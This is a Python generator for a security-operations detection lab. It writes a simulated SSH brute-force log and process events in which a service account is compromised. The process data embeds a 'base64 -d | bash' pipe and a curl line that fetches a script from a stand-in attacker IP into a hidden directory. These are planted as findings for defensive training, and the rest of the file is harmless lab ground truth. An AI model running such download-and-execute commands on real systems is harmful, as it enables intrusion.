#!/usr/bin/env python3
"""Generate benign, attack-like telemetry for the SEC-100 Module 23 detection lab.

This writes two artefacts a SOC analyst sees constantly:

  * auth.log             - a Linux SSH authentication log containing a simulated
                           brute-force burst (many failures from one source IP,
                           then a success) mixed with benign background logins.
  * process_events.jsonl - a process-execution log (one JSON object per line)
                           containing normal activity plus a couple of anomalous
                           processes (an encoded command, a suspicious download).

The data is 100% SIMULATED. No network connection is made, no real service is
touched, nothing leaves your machine. The only "attacker" IP used is
203.0.113.66, which is inside the RFC 5737 TEST-NET-3 documentation range and is
not a real host. The content is fixed (deterministic), so your detections have a
known, checkable ground truth; re-running the generator reproduces it exactly.

Usage:
    python3 -I generate_telemetry.py            # writes ./data/*
    python3 -I generate_telemetry.py --out DIR  # writes DIR/*

Run with -I (isolated mode) as a good habit when handling data files.
"""
import argparse
import json
import os

ATTACKER_IP = "203.0.113.66"          # RFC 5737 TEST-NET-3 (documentation; not routable to a real host)
COMPROMISED_USER = "svc_backup"

# --- auth.log (syslog-style SSH lines) -------------------------------------
AUTH_LINES = [
    "Dec 16 07:58:03 workstation01 sshd[1788]: Server listening on 0.0.0.0 port 22.",
    "Dec 16 08:02:11 workstation01 sshd[1890]: Accepted password for alice from 10.0.0.23 port 49210 ssh2",
    "Dec 16 08:02:11 workstation01 sshd[1890]: pam_unix(sshd:session): session opened for user alice by (uid=0)",
    "Dec 16 08:17:44 workstation01 sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/apt update",
    "Dec 16 08:40:55 workstation01 sshd[1902]: Failed password for bob from 10.0.0.41 port 49233 ssh2",
    "Dec 16 08:41:02 workstation01 sshd[1902]: Accepted password for bob from 10.0.0.41 port 49233 ssh2",
    "Dec 16 08:41:02 workstation01 sshd[1902]: pam_unix(sshd:session): session opened for user bob by (uid=0)",
    "Dec 16 09:05:19 workstation01 sshd[1988]: Failed password for carol from 10.0.0.52 port 50110 ssh2",
    "Dec 16 09:14:02 workstation01 sshd[2011]: Failed password for invalid user admin from 203.0.113.66 port 51002 ssh2",
    "Dec 16 09:14:05 workstation01 sshd[2012]: Failed password for invalid user admin from 203.0.113.66 port 51004 ssh2",
    "Dec 16 09:14:08 workstation01 sshd[2013]: Failed password for root from 203.0.113.66 port 51006 ssh2",
    "Dec 16 09:14:12 workstation01 sshd[2014]: Failed password for root from 203.0.113.66 port 51008 ssh2",
    "Dec 16 09:14:16 workstation01 sshd[2015]: Failed password for invalid user test from 203.0.113.66 port 51010 ssh2",
    "Dec 16 09:14:20 workstation01 sshd[2016]: Failed password for invalid user oracle from 203.0.113.66 port 51012 ssh2",
    "Dec 16 09:14:25 workstation01 sshd[2017]: Failed password for invalid user postgres from 203.0.113.66 port 51014 ssh2",
    "Dec 16 09:14:31 workstation01 sshd[2018]: Failed password for invalid user ubuntu from 203.0.113.66 port 51016 ssh2",
    "Dec 16 09:14:38 workstation01 sshd[2019]: Failed password for svc_backup from 203.0.113.66 port 51018 ssh2",
    "Dec 16 09:14:46 workstation01 sshd[2020]: Failed password for svc_backup from 203.0.113.66 port 51020 ssh2",
    "Dec 16 09:15:03 workstation01 sshd[2021]: Failed password for svc_backup from 203.0.113.66 port 51022 ssh2",
    "Dec 16 09:15:28 workstation01 sshd[2044]: Failed password for svc_backup from 203.0.113.66 port 51044 ssh2",
    "Dec 16 09:15:30 workstation01 sshd[2044]: Accepted password for svc_backup from 203.0.113.66 port 51044 ssh2",
    "Dec 16 09:15:30 workstation01 sshd[2044]: pam_unix(sshd:session): session opened for user svc_backup by (uid=0)",
    "Dec 16 09:18:52 workstation01 sshd[2051]: Accepted password for alice from 10.0.0.23 port 49512 ssh2",
    "Dec 16 09:18:52 workstation01 sshd[2051]: pam_unix(sshd:session): session opened for user alice by (uid=0)",
    "Dec 16 09:41:07 workstation01 sshd[2051]: pam_unix(sshd:session): session closed for user alice",
]

# --- process_events.jsonl ---------------------------------------------------
# The encoded cmdline below carries a base64 blob. Decoding it reveals the marker
# you recover in the lab. This simulates T1027 (obfuscation) + T1059 (shell).
PROCESS_EVENTS = [
    {"ts": "2026-12-16T08:02:12", "host": "workstation01", "user": "alice", "pid": 1891, "ppid": 1890, "process": "bash", "cmdline": "-bash"},
    {"ts": "2026-12-16T08:03:40", "host": "workstation01", "user": "alice", "pid": 1920, "ppid": 1891, "process": "ls", "cmdline": "ls -la /home/alice"},
    {"ts": "2026-12-16T08:17:44", "host": "workstation01", "user": "root", "pid": 1955, "ppid": 1891, "process": "apt", "cmdline": "/usr/bin/apt update"},
    {"ts": "2026-12-16T08:41:03", "host": "workstation01", "user": "bob", "pid": 1903, "ppid": 1902, "process": "bash", "cmdline": "-bash"},
    {"ts": "2026-12-16T08:41:19", "host": "workstation01", "user": "bob", "pid": 1931, "ppid": 1903, "process": "cat", "cmdline": "cat /etc/hostname"},
    {"ts": "2026-12-16T09:00:01", "host": "workstation01", "user": "root", "pid": 1970, "ppid": 1, "process": "cron", "cmdline": "/usr/sbin/cron -f"},
    {"ts": "2026-12-16T09:00:01", "host": "workstation01", "user": "root", "pid": 1971, "ppid": 1970, "process": "logrotate", "cmdline": "/usr/sbin/logrotate /etc/logrotate.conf"},
    {"ts": "2026-12-16T09:15:31", "host": "workstation01", "user": "svc_backup", "pid": 2045, "ppid": 2044, "process": "bash", "cmdline": "-bash"},
    {"ts": "2026-12-16T09:15:33", "host": "workstation01", "user": "svc_backup", "pid": 2052, "ppid": 2045, "process": "id", "cmdline": "id"},
    {"ts": "2026-12-16T09:15:36", "host": "workstation01", "user": "svc_backup", "pid": 2061, "ppid": 2045, "process": "bash", "cmdline": "bash -c echo U0VDMTAwe2VuYzBkZWRfcGF5bDBhZF9zcDB0dGVkfQ== | base64 -d | bash"},
    {"ts": "2026-12-16T09:15:40", "host": "workstation01", "user": "svc_backup", "pid": 2066, "ppid": 2061, "process": "curl", "cmdline": "curl -s http://203.0.113.66/u.sh -o /tmp/.cache/.u.sh"},
    {"ts": "2026-12-16T09:15:44", "host": "workstation01", "user": "svc_backup", "pid": 2070, "ppid": 2045, "process": "whoami", "cmdline": "whoami"},
    {"ts": "2026-12-16T09:18:53", "host": "workstation01", "user": "alice", "pid": 2052, "ppid": 2051, "process": "bash", "cmdline": "-bash"},
    {"ts": "2026-12-16T09:19:10", "host": "workstation01", "user": "alice", "pid": 2080, "ppid": 2052, "process": "vim", "cmdline": "vim notes.txt"},
    {"ts": "2026-12-16T09:30:00", "host": "workstation01", "user": "root", "pid": 2100, "ppid": 1, "process": "sshd", "cmdline": "/usr/sbin/sshd -D"},
]


def main():
    parser = argparse.ArgumentParser(description="Generate benign attack-like telemetry for the Module 23 lab.")
    default_out = os.path.join(os.path.dirname(os.path.abspath(__file__)), "data")
    parser.add_argument("--out", default=default_out, help="output directory (default: ./data next to this script)")
    args = parser.parse_args()

    os.makedirs(args.out, exist_ok=True)
    auth_path = os.path.join(args.out, "auth.log")
    proc_path = os.path.join(args.out, "process_events.jsonl")

    with open(auth_path, "w", encoding="utf-8") as fh:
        fh.write("\n".join(AUTH_LINES) + "\n")

    with open(proc_path, "w", encoding="utf-8") as fh:
        for event in PROCESS_EVENTS:
            fh.write(json.dumps(event) + "\n")

    failed_from_attacker = sum(
        1 for ln in AUTH_LINES if "Failed password" in ln and ATTACKER_IP in ln
    )
    print("Telemetry generated (benign / simulated):")
    print("  {}  ({} lines)".format(auth_path, len(AUTH_LINES)))
    print("  {}  ({} events)".format(proc_path, len(PROCESS_EVENTS)))
    print()
    print("Hint: there is a brute-force burst from one source IP, then a success.")
    print("      There are also a couple of anomalous process events to find.")
    print("Nothing here touched a network or a real system. Happy hunting.")


if __name__ == "__main__":
    main()
